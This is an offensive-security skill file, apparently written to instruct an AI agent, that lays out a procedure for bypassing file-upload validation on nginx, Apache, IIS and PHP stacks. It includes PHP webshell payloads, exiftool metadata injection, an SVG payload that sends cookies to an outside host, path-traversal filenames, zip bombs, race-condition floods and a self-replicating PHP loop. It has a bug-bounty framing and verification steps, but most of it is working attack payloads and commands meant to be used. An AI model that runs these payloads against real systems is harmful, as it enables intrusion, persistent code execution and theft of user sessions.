---
name: file-upload-deepdive
description: "File upload bypass: per-stack, polyglot, metadata, webshell"
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [web, upload, polyglot, webshell, exif, iis, apache, nginx, php]
    related_skills: [rce-anything, pdf-export-attacks, web-exploitation, bug-bounty-reporting]
---

# File Upload Deep Dive

`rce-anything` treats upload as one step toward code execution. This skill goes deeper: how each stack parses uploaded filenames and bodies, which validation layer (extension vs content-type vs magic bytes) each check belongs to, and payloads that satisfy all layers at once.

## When to Use

- Any file-accepting endpoint: avatars, imports, attachments, CVs, templates, firmware.
- Generic "invalid file" rejection — need to identify WHICH layer rejected it.
- Known stack (nginx/Apache/IIS/PHP/Node/Java) and you want parser-specific bypasses.
- Upload dir served by a script handler.

## Procedure

1. **Map the validation layers.** Upload five probes: `.txt` (baseline), `.php`/`.jsp` (extension block), real PNG + `<?php system($_GET['c']); ?>` renamed `.php`, same PNG original extension, `GIF89a`-prefixed script renamed `.php`. Which probe fails reveals the pipeline: extension-block-only vs magic-byte-only vs blocklist. Enumerate blocklists: `phtml, pht, php3-8, phar, php.test, .php/.` (trailing), `.php%00.txt` (PHP<5.3.4), `.Php` (case-insensitive FS: Windows, macOS default).
   *Check:* `curl -s -o /dev/null -w "%{http_code}" -F "file=@probe.phtml" $URL` across all candidate extensions; the pass-set defines the attack surface.

2. **Per-stack filename parsing.**
   - **nginx:** path-info off-by-one: `/upload/x.png/.php` executes `x.png` if `cgi.fix_pathinfo=1` (default) and FPM lacks `security.limit_extensions` hardening. Also `..%2f` traversal in download endpoints.
   - **Apache:** `AddHandler application/x-httpd-php` executes any basename *containing* `.php`: `shell.php.jpg` (fails under `AddType`). `.htaccess` upload = handler takeover: `AddType application/x-httpd-php .abc` then upload `shell.abc`; also `php_value auto_prepend_file`.
   - **IIS 6:** `shell.asp;.jpg` (semicolon cut); folder named `shell.asp` makes all contents execute. **IIS 7.x:** same path-info bug as nginx. Trailing dot/space stripped by Windows: raw multipart bytes `shell.aspx.` / `shell.aspx ` land as `shell.aspx`. NTFS ADS: `shell.aspx::$DATA`. Short-name (`~`) requests leak filtered filenames — use IIS_shortname_scanner.
   - **PHP:** `.phar` executes if `phar.readonly=0`; `phar://evil.phar` on any file op triggers metadata deserialization (gadget chain). `PHP_SESSION_UPLOAD_PROGRESS` poisons sessions if session data is included.
   *Check:* upload matching payload + `<?php echo "PWN".php_uname(); ?>`, request it; compare with `Server:` banner before concluding.

3. **Magic bytes and metadata.**
   - GIF polyglot: prepend `GIF89a` — passes `getimagesize()`.
   - Exif injection: `exiftool "-Comment=<?php system($_GET[0]); ?>" x.jpg` — survives only if pipeline preserves EXIF; if re-encoded, pivot to extension/path tricks.
   - PNG IDAT pixel payloads when the validator recompresses.
   - ImageMagick pipelines: SVG `<image href="msl:...">` or EXIF profile delegates (ImageTragick family) — the benign upload's *processing* is the sink.
   *Check:* `exiftool` the downloaded copy to confirm payload survived round-trip; OOB callback for delegate execution.

4. **Non-script payloads.**
   - SVG XSS: `<svg onload="fetch('//your.oob/'+document.cookie)">` — fires only when served inline from app origin. Also xhtml/html inline.
   - Zip bombs against server-side unzip (imports, AV scans): recursive exhausts disk, high-ratio exhausts memory.
   - Converter metadata RCE: PostScript `%!PS` to Ghostscript, OOXML XXE via `[Content_Types].xml` in docx imports — converter stage belongs to `pdf-export-attacks`.
   *Check:* OOB callback for XSS/XXE; 500/timeout on zip bombs = landed.

5. **Path traversal and races.**
   - Filename traversal when server does `move_uploaded_file($tmp, $dir.$name)`: `../../` escape into webroot, overwrite `.htaccess`/`web.config`; try `..\\` and `%2e%2e%2f` when `../` is stripped.
   - Race on AV-scan-and-delete: flood `curl $URL/uploads/shell.php?c=id` in parallel with repeated uploads to hit the write→delete window; or self-replicating payload `while(true){copy(__FILE__,$i++.'.php');sleep(1);}`.
   - Chunked upload: arbitrary `chunkNumber` overwrites scanned-clean chunks out of order; resume abuse reassembles into a controlled path.
   *Check:* count HTTP 200s containing `PWN` during the race flood; one 200 = window found.

6. **Chain to execution.** Map the request path (direct GET vs include), verify execution, hand to `rce-anything` or `pdf-export-attacks`.

## Pitfalls

- Run the 5-probe matrix before guessing — many apps enforce limited upload attempts.
- `security.limit_extensions=.php` (modern FPM default) kills nginx/Apache path-info tricks; FPM hardening answers "Access denied."
- Apache 2.4 `AddType` executes only exact `.php` endings — check the directive class via banner/behavior before concluding.
- Windows strips trailing dot/space on NTFS, but server-side filters may run before rename — send raw bytes; curl may normalize them.
- SVG XSS from a separate CDN domain is self-XSS-grade — downgrade severity.
- Exif payloads die on re-encode; download the stored file first.

## Verification (MANDATORY)

1. **Fresh reproduce raw output:** rerun the upload→request chain clean; capture raw curl output (stored filename + response containing `PWN`/OOB callback). Don't trust recon-session hits.
2. **Negative control:** benign file of the same type must NOT execute/callback; confirm blocked extensions still 403.
3. **Artifact check within 60s:** re-request the stored URL and `exiftool`/`strings` the fetched copy within 60s to confirm persistence, stored name, and payload intactness (pipelines may clean/rename fast).
4. **CONFIRMED/REJECTED:** CONFIRMED only with execution/OOB proof; mark failed hypotheses (e.g. path-info blocked) REJECTED and delete rejected payload artifacts from the target immediately.

## Handoff

- `rce-anything` — upgrade confirmed webshell to full RCE.
- `pdf-export-attacks` — converter-stage payloads for document/image sinks.
- `web-exploitation` — chaining: auth context, CSRF on upload, stored XSS coordination.
- `bug-bounty-reporting` — package CONFIRMED findings with raw evidence; REJECTED hypotheses into "tested and failed".
